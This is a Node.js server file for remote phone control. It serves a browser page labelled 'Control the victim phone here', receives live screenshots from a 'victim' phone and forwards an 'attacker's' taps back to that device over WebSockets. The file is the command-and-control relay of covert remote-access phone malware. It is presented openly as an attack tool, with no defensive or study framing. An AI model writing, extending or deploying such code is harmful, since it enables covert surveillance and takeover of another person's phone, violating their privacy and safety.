const express = require('express');
const http = require('http');
const WebSocket = require('ws');

const app = express();
const server = http.createServer(app);
const wss = new WebSocket.Server({ server });

let clients = {}; // roomId -> [sockets]
let lastScreenshot = ""; // for browser viewer

// 1. BROWSER VIEWER - This is now the ONLY place to view/control
app.get('/', (req, res) => {
  res.send(`
    <h1>Phone Control Server - LIVE</h1>
    <p>Control the victim phone here.</p>
    <img id="screen" style="width:300px;border:2px solid black" />
    <p>Status: <span id="status">Connected</span></p>
    
    <!-- Hidden input to capture clicks -->
    <input type="hidden" id="clickX" />
    <input type="hidden" id="clickY" />

    <script>
      const ws = new WebSocket('ws://' + location.host);
      let isConnected = false;

      ws.onopen = () => {
        console.log("Connected to server");
        document.getElementById('status').innerText = "Connected";
        
        // Join as controller
        ws.send(JSON.stringify({ type: "join", room: "1234", role: "controller" }));
      };

      ws.onmessage = (event) => {
        let data = JSON.parse(event.data);
        
        if (data.type === "screen") {
          // Update the image on the website
          document.getElementById('screen').src = data.img;
        }
      };

      // Handle clicks on the image
      document.getElementById('screen').addEventListener('click', (e) => {
        const rect = e.target.getBoundingClientRect();
        const x = e.clientX - rect.left;
        const y = e.clientY - rect.top;
        
        // Send click to server
        ws.send(JSON.stringify({
          type: "touch",
          x: x,
          y: y,
          action: "click"
        }));
      });
    </script>
  `);
});

app.get('/last', (req, res) => {
  res.json({ img: lastScreenshot });
});

// 2. WEBSOCKET RELAY - Phone to Phone
wss.on('connection', (ws) => {
  let room = "";
  let role = "";

  ws.on('message', (msg) => {
    try {
      let data = JSON.parse(msg);
      
      // Join room: {type:"join", room:"1234", role:"controlled" or "controller"}
      if(data.type === "join") {
        room = data.room;
        role = data.role;
        
        // Store role on the socket object
        ws._role = role; 
        
        if(!clients[room]) clients[room] = [];
        clients[room].push(ws);
        console.log(role + " joined room " + room);
        return;
      }

      // Screenshot from controlled phone (Victim)
      if(data.type === "screen") {
        lastScreenshot = data.img; // Save for browser viewer
        
        // FIX: Send screenshot ONLY to the Browser Viewer (which acts as controller)
        // We don't send it to the attacker's phone anymore.
        if(clients[room]) {
          clients[room].forEach(s => {
            // If this socket is a controller (browser), send the screen
            if (s !== ws && s.readyState === 1 && s._role === 'controller') {
              s.send(msg);
            }
          });
        }
      }

      // Touch from controller (Browser/Attacker)
      if(data.type === "touch") {
        // Forward the touch event ONLY to the Controlled phone (Victim)
        if(clients[room]) {
          clients[room].forEach(s => {
            if (s !== ws && s.readyState === 1 && s._role === 'controlled') {
              s.send(msg);
            }
          });
        }
      }

    } catch(e) {
      console.log("bad message", e);
    }
  });

  ws.on('close', () => {
    if(clients[room]) clients[room] = clients[room].filter(s => s !== ws);
  });
});

const PORT = process.env.PORT || 10000;
server.listen(PORT, () => console.log("Running on " + PORT));
